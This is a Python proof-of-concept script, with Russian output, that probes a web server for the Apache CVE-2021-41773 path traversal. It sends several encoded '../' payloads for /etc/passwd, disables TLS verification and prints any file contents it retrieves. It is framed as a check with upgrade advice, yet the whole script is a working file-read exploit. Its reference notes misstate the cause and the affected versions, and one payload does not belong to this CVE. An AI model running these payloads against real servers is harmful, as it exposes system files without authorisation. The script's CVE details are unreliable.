import requests
import urllib.parse


def check_cve_2021_41773(target_url):

    print("Эмуляция проверки CVE-2021-41773 (Apache Path Traversal)")
    print("Целевой URL:", target_url)

    payloads = [
        "/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        "/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/etc/passwd",
        "/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        "/cgi-bin/test.pl?file=../../../etc/passwd",
        "/cgi-bin/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
    ]

    vulnerable = False

    for i, payload in enumerate(payloads, 1):

        attack_url = urllib.parse.urljoin(target_url, payload)
    
        print(f"\n[{i}] Тестирование payload:")
        print(f"    Payload: {payload}")
        print(f"    Полный URL: {attack_url}")

        try:
            headers = {
                'User-Agent': 'Apache-PathTraversal-PoC/1.0',
                'Accept': '*/*'
            }

            response = requests.get(
                attack_url,
                headers=headers,
                timeout=5,
                verify=False
            )

            print(f"    Код ответа: {response.status_code}")
            print(f"    Размер ответа: {len(response.text)} байт")

            if response.status_code == 200:
                content = response.text[:100].lower()
                suspicious_keywords = ['root:', 'bin/', 'daemon:', 'nologin']

                if any(keyword in content for keyword in suspicious_keywords):
                    print(f"    ВЫЯВЛЕНА ПОТЕНЦИАЛЬНАЯ УЯЗВИМОСТЬ")
                    print(f"    Обнаружены признаки файла /etc/passwd")
                    vulnerable = True

                    print(f"\n    Начало ответа (первые 200 символов):")
                    print(response.text[:200])
                else:
                    print(f"    Ответ 200 OK, но не похож на /etc/passwd")
            elif response.status_code == 403:
                print(f"    Доступ запрещен (ожидаемое поведение)")
            elif response.status_code == 404:
                print(f"    Ресурс не найден")
            else:
                print(f"    Нестандартный код ответа: {response.status_code}")

        except requests.exceptions.Timeout:
            print(f"    Таймаут запроса")
        except requests.exceptions.SSLError:
            print(f"    Ошибка SSL, пробуем без проверки...")
        except requests.exceptions.RequestException as e:
            print(f"    Ошибка подключения: {e}")

    print("РЕЗУЛЬТАТ ПРОВЕРКИ:")

    if vulnerable:
        print("СЕРВЕР ПОТЕНЦИАЛЬНО УЯЗВИМ К CVE-2021-41773")
        print("Apache 2.4.49 может позволять читать файлы вне корневой директории")
        print("Рекомендуется немедленно обновить Apache до версии 2.4.50+")
    else:
        print("Признаки уязвимости CVE-2021-41773 не обнаружены")
        print("Сервер либо не уязвим, либо правильно настроен")

    print("\nСПРАВОЧНАЯ ИНФОРМАЦИЯ:")
    print("• CVE: CVE-2021-41773")
    print("• Уязвимые версии: Apache HTTP Server 2.4.49 и ниже")
    print("• Описание: Path Traversal в mod_proxy при неверной конфигурации")
    print("• Исправление: Обновить до Apache 2.4.50 или выше")


def main():
    target_url = "http://example.com/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"  # Замените на тестовый URL

    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    check_cve_2021_41773(target_url)


if __name__ == "__main__":
    main()
